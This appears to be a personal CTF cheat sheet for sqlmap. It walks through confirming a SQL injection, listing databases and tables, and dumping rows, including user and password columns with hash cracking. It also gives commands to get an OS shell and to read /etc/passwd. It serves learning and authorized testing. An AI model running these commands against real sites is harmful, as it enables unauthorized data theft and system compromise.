# sqlmap — Automated SQL Injection

> Placeholders: `<URL>` full URL incl. the vulnerable query string, `<PARAM>` the
> injectable parameter, `<TABLE>` a table name.
>
> See also: deeper manual payloads in
> [`../references/PayloadsAllTheThings/SQL Injection/SQLmap.md`](../references/PayloadsAllTheThings/SQL%20Injection/SQLmap.md)

## How to use it

**What sqlmap does:** you point it at a parameter you suspect is injectable. It fires
many SQL-injection payloads at that parameter, watches how the app responds, and if it
finds a working injection it can then use it to read the database for you — list
databases/tables, dump rows, sometimes even read files or get a shell. You don't write
SQL; sqlmap figures out the technique (error-based, boolean-blind, time-blind, UNION,
stacked queries) on its own.

### Step 0 — Find something to point it at
First you need a request that contains user input reaching the database. Typical sources:
- A **URL with a query string**, e.g. `http://site/products?order=title` → the injectable
  bit is `order`.
- A **form / POST body**, e.g. a login or search box.
- Anything in **Burp Suite** you can save (`Save item`) → feed it with `-r`.

You don't need to know *which* parameter is vulnerable up front — sqlmap can test all of
them. But naming one with `-p` is much faster when you have a guess.

### Step 1 — Confirm the injection
Throw payloads at the target and let sqlmap tell you if it's injectable and what the DBMS is:

```bash
sqlmap -u "<URL>?order=title" -p order --batch
```

- If it finds injection, it prints the parameter, the techniques that worked, and the
  backend DBMS (MySQL, MSSQL, PostgreSQL, …). It caches this, so later commands are fast.
- `--batch` tells it to stop asking you questions and just take sensible defaults.
- Found nothing? Raise the thoroughness: `--level=5 --risk=1` (see Step 1b).

### Step 1b — Push harder if needed
```bash
sqlmap -u "<URL>?order=title" -p order --level=5 --risk=1 --fingerprint
```
`--level` (1–5) controls *how many places* it tests (also cookies, headers, etc.) and how
many payloads. `--risk` (1–3) allows heavier payloads. Start low, raise only if clean —
high levels are slow.

### Step 2 — Explore the database
Once injection is confirmed, walk down from databases → tables → columns → rows:

```bash
sqlmap -u "<URL>?order=title" -p order --dbs                 # list databases
sqlmap -u "<URL>?order=title" -p order -D <DB> --tables      # tables in one DB
sqlmap -u "<URL>?order=title" -p order -D <DB> -T <TABLE> --columns   # its columns
```

### Step 3 — Dump the data you want
```bash
sqlmap -u "<URL>?order=title" -p order -D <DB> -T <TABLE> --dump   # one table
sqlmap -u "<URL>?order=title" -p order -D <DB> -T users -C user,password --dump   # just two columns
```
In CTFs the flag is usually a row in some obvious table (`flag`, `users`, `secrets`),
so you can often skip straight to `-T <TABLE> --dump`.

### Reading the output
- Confirmed injections and the DBMS are printed in the first run and **cached** under
  `~/.local/share/sqlmap/output/<host>/` — rerunning is fast and resumable.
- `--dump` results are shown as a table in the terminal *and* saved as `.csv` in that
  output folder.
- If a column looks like password hashes, sqlmap offers to crack them with a dictionary —
  say yes (`--batch` auto-says yes).

---

## Workflow (from the box I captured)

```bash
# 1. Fingerprint the DBMS on the `order` parameter
sqlmap -u "<URL>?order=title" \
  -p order \
  --level=5 \
  --risk=1 \
  --fingerprint

# 2. List tables once injection is confirmed
sqlmap -u "<URL>?order=title" -p order --tables

# 3. Dump a specific table
sqlmap -u "<URL>?order=title" -p order -T <TABLE> --dump
```

## Flag reference
- `-u "<URL>"`   — target URL (quote it; include the query string)
- `-p <PARAM>`   — test only this parameter (faster, targeted)
- `--level=1..5` — how thoroughly to test (headers, cookies, etc). 5 = most payloads
- `--risk=1..3`  — riskier payloads (3 can modify data — be careful)
- `--fingerprint`— identify the DBMS/version
- `--dbs`        — list databases
- `--tables`     — list tables  (add `-D <DB>` to scope to a database)
- `--columns`    — list columns (`-T <TABLE>`)
- `--dump`       — extract rows (`-T <TABLE>`, or `--dump-all`)
- `--batch`      — never prompt, take defaults (good for scripting)

## Common extras
```bash
# From a saved Burp request (handles POST/cookies/headers for you)
sqlmap -r request.txt -p <PARAM> --batch

# Authenticated / with a session cookie
sqlmap -u "<URL>" --cookie="PHPSESSID=..." -p <PARAM>

# POST data
sqlmap -u "<URL>" --data="user=a&pass=b" -p user

# Get an OS shell / read files (when stacked queries or FILE priv allow)
sqlmap -u "<URL>" -p <PARAM> --os-shell
sqlmap -u "<URL>" -p <PARAM> --file-read=/etc/passwd
```

## Tips
- Start low (`--level=1 --risk=1`) and raise only if nothing is found — high levels are slow.
- `--batch` + `--threads=5` speeds up long dumps.
- If the app uses Burp, `-r request.txt` is the most reliable way to reproduce the exact request.
